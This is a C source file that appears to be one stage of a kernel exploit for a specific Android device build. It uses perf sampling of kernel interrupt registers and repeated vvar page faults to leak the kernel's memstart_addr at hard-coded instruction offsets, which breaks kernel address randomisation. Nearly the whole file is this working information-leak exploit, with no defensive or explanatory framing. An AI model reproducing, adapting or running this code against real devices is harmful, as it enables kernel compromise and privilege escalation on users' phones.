/* Exact TAS-AL00 .305 read-only memstart_addr witness.
 *
 * vvar_fault:
 *   +0x4c  ldr x9, [memstart_addr]
 *   +0x50  neg x9, x9, asr #12
 *   +0x54  sub ...
 *
 * Therefore a sampled PC at +0x50 exposes the raw value in x9, while a PC at
 * +0x54 exposes -(memstart_addr >> 12).  The two forms are reconstructed
 * independently in each of two complete perf phases.
 */
#define _GNU_SOURCE
#include "memstart_capture.h"

#include "ring_tail.h"
#include "target.h"

#include <errno.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define OFF_VVAR_FAULT             0x000937e4ULL
#define OFF_VVAR_FAULT_END         0x000938a8ULL
#define OFF_VVAR_RAW_PC            0x00093834ULL
#define OFF_VVAR_DERIVED_PC        0x00093838ULL

#define PERF_DATA_PAGES            128U
#define PERF_SAMPLE_PERIOD         10007ULL
#define MAX_PHASE_CALLS            300000U
#define MAX_PHASE_NS               900000000LL
#define CANDIDATE_SLOTS            32U
#define MIN_WINDOW_VOTES           2U
#define ARM64_PA_LIMIT             (1ULL << 48)
#define ARM64_LINEAR_SIZE          (TAS305_LINEAR_END - TAS305_LINEAR_START)
#define MEMSTART_ALIGNMENT         0x10000ULL

struct perf_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *data;
    size_t data_size;
    size_t map_size;
};

struct candidate {
    uint64_t value;
    unsigned count;
    int used;
};

struct phase_result {
    struct candidate raw[CANDIDATE_SLOTS];
    struct candidate derived[CANDIDATE_SLOTS];
    unsigned samples;
    unsigned kernel_samples;
    unsigned faults;
    unsigned trigger_errors;
    unsigned lost;
    unsigned malformed;
    unsigned throttled;
};

static void ring_copy(void *dst, const struct perf_ring *ring, uint64_t at,
                      size_t length) {
    size_t first = ring->data_size - (size_t)(at % ring->data_size);
    if (first > length) first = length;
    memcpy(dst, ring->data + at % ring->data_size, first);
    if (first < length)
        memcpy((unsigned char *)dst + first, ring->data, length - first);
}

static int memstart_valid(uint64_t value) {
    return (value & (MEMSTART_ALIGNMENT - 1U)) == 0 &&
           value < ARM64_PA_LIMIT &&
           value <= ARM64_PA_LIMIT - ARM64_LINEAR_SIZE;
}

static int kernel_pc(uint64_t value) {
    return value >= 0xffff000000000000ULL && value < PERF_CONTEXT_MAX &&
           (value & 3U) == 0;
}

static int pc_pair_ok(uint64_t ip, uint64_t pc) {
    if (!kernel_pc(ip) || !kernel_pc(pc)) return 0;
    return (ip > pc ? ip - pc : pc - ip) <= 16U;
}

static int add_candidate(struct candidate table[CANDIDATE_SLOTS],
                         uint64_t value) {
    if (!memstart_valid(value)) return -1;
    for (unsigned i = 0; i < CANDIDATE_SLOTS; i++) {
        if (table[i].used && table[i].value == value) {
            table[i].count++;
            return 0;
        }
    }
    for (unsigned i = 0; i < CANDIDATE_SLOTS; i++) {
        if (!table[i].used) {
            table[i].used = 1;
            table[i].value = value;
            table[i].count = 1;
            return 0;
        }
    }
    return -1;
}

static int unique_candidate(const struct candidate table[CANDIDATE_SLOTS],
                            uint64_t *value, unsigned *votes) {
    unsigned used = 0;
    uint64_t selected = 0;
    unsigned selected_votes = 0;
    for (unsigned i = 0; i < CANDIDATE_SLOTS; i++) {
        if (!table[i].used) continue;
        used++;
        selected = table[i].value;
        selected_votes = table[i].count;
    }
    if (used != 1 || selected_votes < MIN_WINDOW_VOTES) return -1;
    *value = selected;
    *votes = selected_votes;
    return 0;
}

static int raw_clock(struct timespec *value) {
    return (int)syscall(SYS_clock_gettime, CLOCK_MONOTONIC, value);
}

static int find_vvar(uintptr_t *start, size_t *length) {
    if (!start || !length) return -1;
    *start = 0;
    *length = 0;
    FILE *maps = fopen("/proc/self/maps", "r");
    if (!maps) return -1;
    char line[512];
    unsigned matches = 0;
    while (fgets(line, sizeof(line), maps)) {
        unsigned long long lo = 0, hi = 0;
        char perms[5] = {0};
        char label[64] = {0};
        int fields = sscanf(line, "%llx-%llx %4s %*s %*s %*s %63s",
                            &lo, &hi, perms, label);
        if (fields != 4 || strcmp(label, "[vvar]") != 0) continue;
        if (hi <= lo || (lo & 0xfffULL) || (hi & 0xfffULL) ||
            hi - lo > 0x10000ULL || perms[0] != 'r') {
            (void)fclose(maps);
            return -1;
        }
        *start = (uintptr_t)lo;
        *length = (size_t)(hi - lo);
        matches++;
    }
    int close_result = fclose(maps);
    return close_result == 0 && matches == 1 && *length >= 0x1000U ? 0 : -1;
}

static int start_perf(struct perf_ring *ring) {
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = PERF_ATTR_SIZE_VER4;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = PERF_SAMPLE_PERIOD;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 9) | (1ULL << 32);
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    ring->fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1,
                            PERF_FLAG_FD_CLOEXEC);
    if (ring->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page != 4096) {
        errno = EINVAL;
        return -1;
    }
    ring->map_size = (size_t)page * (PERF_DATA_PAGES + 1U);
    void *map = mmap(NULL, ring->map_size, PROT_READ | PROT_WRITE, MAP_SHARED,
                     ring->fd, 0);
    if (map == MAP_FAILED) return -1;
    ring->meta = map;
    ring->data = (const unsigned char *)map + page;
    ring->data_size = (size_t)page * PERF_DATA_PAGES;
    if ((ring->meta->data_offset == 0) != (ring->meta->data_size == 0)) {
        errno = EINVAL;
        return -1;
    }
    if (ring->meta->data_offset && ring->meta->data_size) {
        if (ring->meta->data_offset >= ring->map_size ||
            ring->meta->data_size < sizeof(struct perf_event_header) ||
            ring->meta->data_size >
                ring->map_size - ring->meta->data_offset) {
            errno = EINVAL;
            return -1;
        }
        ring->data = (const unsigned char *)map + ring->meta->data_offset;
        ring->data_size = ring->meta->data_size;
    }
    return 0;
}

static void close_perf(struct perf_ring *ring) {
    if (ring->meta && ring->meta != MAP_FAILED)
        (void)munmap(ring->meta, ring->map_size);
    if (ring->fd >= 0) (void)close(ring->fd);
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
}

static void route_sample(struct phase_result *phase, uint64_t ip,
                         uint64_t x9, uint64_t pc) {
    const uint64_t base = g_text_base;
    if (!pc_pair_ok(ip, pc) || ip < base + OFF_VVAR_FAULT ||
        ip >= base + OFF_VVAR_FAULT_END ||
        pc < base + OFF_VVAR_FAULT || pc >= base + OFF_VVAR_FAULT_END)
        return;
    if (pc == base + OFF_VVAR_RAW_PC) {
        if (add_candidate(phase->raw, x9)) phase->malformed++;
    } else if (pc == base + OFF_VVAR_DERIVED_PC) {
        uint64_t pages = 0U - x9;
        if (pages > (ARM64_PA_LIMIT - 1U) >> 12) {
            phase->malformed++;
            return;
        }
        uint64_t reconstructed = pages << 12;
        if (add_candidate(phase->derived, reconstructed))
            phase->malformed++;
    }
}

static void drain_perf(struct perf_ring *ring, struct phase_result *phase) {
    uint64_t head = __atomic_load_n(&ring->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = ring->meta->data_tail;
    if (head < tail || head - tail > ring->data_size) {
        phase->lost++;
        __atomic_store_n(&ring->meta->data_tail, head, __ATOMIC_RELEASE);
        return;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header header;
        ring_copy(&header, ring, tail, sizeof(header));
        if (header.size < sizeof(header) || header.size > ring->data_size ||
            header.size > head - tail) {
            phase->malformed++;
            tail = head;
            break;
        }
        if (header.type == PERF_RECORD_SAMPLE) {
            phase->samples++;
            if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                PERF_RECORD_MISC_KERNEL) {
                phase->kernel_samples++;
                if (header.size != sizeof(header) + 32U) {
                    phase->malformed++;
                } else {
                    uint64_t row[4]; /* IP, ABI, x9, PC */
                    ring_copy(row, ring, tail + sizeof(header), sizeof(row));
                    if (row[1] != PERF_SAMPLE_REGS_ABI_64)
                        phase->malformed++;
                    else
                        route_sample(phase, row[0], row[2], row[3]);
                }
            }
        } else if (header.type == PERF_RECORD_LOST ||
                   header.type == PERF_RECORD_LOST_SAMPLES) {
            phase->lost++;
        } else if (header.type == PERF_RECORD_THROTTLE ||
                   header.type == PERF_RECORD_UNTHROTTLE) {
            phase->throttled++;
        }
        tail += header.size;
    }
    reject_partial_tail(head, &tail, &phase->malformed);
    __atomic_store_n(&ring->meta->data_tail, tail, __ATOMIC_RELEASE);
}

static int run_phase(uintptr_t vvar, size_t vvar_length,
                     struct phase_result *phase) {
    struct perf_ring ring;
    if (start_perf(&ring)) {
        close_perf(&ring);
        return -1;
    }
    if (ioctl(ring.fd, PERF_EVENT_IOC_RESET, 0) ||
        ioctl(ring.fd, PERF_EVENT_IOC_ENABLE, 0)) {
        close_perf(&ring);
        return -1;
    }
    struct timespec start = {0}, now = {0};
    if (raw_clock(&start)) {
        close_perf(&ring);
        return -1;
    }
    volatile const unsigned char *first =
        (volatile const unsigned char *)(uintptr_t)vvar;
    volatile unsigned char sink = 0;
    for (unsigned call = 0; call < MAX_PHASE_CALLS; call++) {
        if (madvise((void *)(uintptr_t)vvar, vvar_length, MADV_DONTNEED)) {
            phase->trigger_errors++;
            break;
        }
        sink ^= *first;
        phase->faults++;
        if ((call & 255U) == 255U) {
            drain_perf(&ring, phase);
            if (raw_clock(&now)) {
                phase->trigger_errors++;
                break;
            }
            int64_t elapsed = (int64_t)(now.tv_sec - start.tv_sec) *
                                  1000000000LL +
                              (int64_t)now.tv_nsec - start.tv_nsec;
            if (elapsed < 0 || elapsed >= MAX_PHASE_NS) break;
            sched_yield();
        }
    }
    (void)sink;
    int disable_result = ioctl(ring.fd, PERF_EVENT_IOC_DISABLE, 0);
    drain_perf(&ring, phase);
    close_perf(&ring);
    return disable_result == 0 && !phase->trigger_errors ? 0 : -1;
}

int capture_memstart_addr(struct memstart_capture_result *out) {
    if (!out) return -1;
    memset(out, 0, sizeof(*out));
    if (!tas305_kernel_ptr(g_text_base) || (g_text_base & 0xfffULL) ||
        (g_text_base & 0x1fffffULL) != 0x80000ULL)
        return -1;

    uintptr_t vvar = 0;
    size_t vvar_length = 0;
    if (find_vvar(&vvar, &vvar_length)) return -1;

    struct phase_result phase[2];
    memset(phase, 0, sizeof(phase));
    uint64_t accepted[2] = {0};
    for (unsigned i = 0; i < 2; i++) {
        if (run_phase(vvar, vvar_length, &phase[i])) return -1;
        uint64_t raw = 0, derived = 0;
        unsigned raw_votes = 0, derived_votes = 0;
        if (phase[i].lost || phase[i].malformed || phase[i].throttled ||
            unique_candidate(phase[i].raw, &raw, &raw_votes) ||
            unique_candidate(phase[i].derived, &derived, &derived_votes) ||
            raw != derived || !memstart_valid(raw))
            return -1;
        accepted[i] = raw;
        out->raw_votes[i] = raw_votes;
        out->derived_votes[i] = derived_votes;
        out->samples[i] = phase[i].samples;
        out->kernel_samples[i] = phase[i].kernel_samples;
        out->faults[i] = phase[i].faults;
        out->lost[i] = phase[i].lost;
        out->malformed[i] = phase[i].malformed;
        out->throttled[i] = phase[i].throttled;
    }
    if (accepted[0] != accepted[1]) return -1;
    out->memstart_addr = accepted[0];
    printf("MEMSTART_WITNESS value=0x%016llx raw=%u/%u derived=%u/%u "
           "faults=%u/%u\n",
           (unsigned long long)out->memstart_addr, out->raw_votes[0],
           out->raw_votes[1], out->derived_votes[0],
           out->derived_votes[1], out->faults[0], out->faults[1]);
    return 0;
}
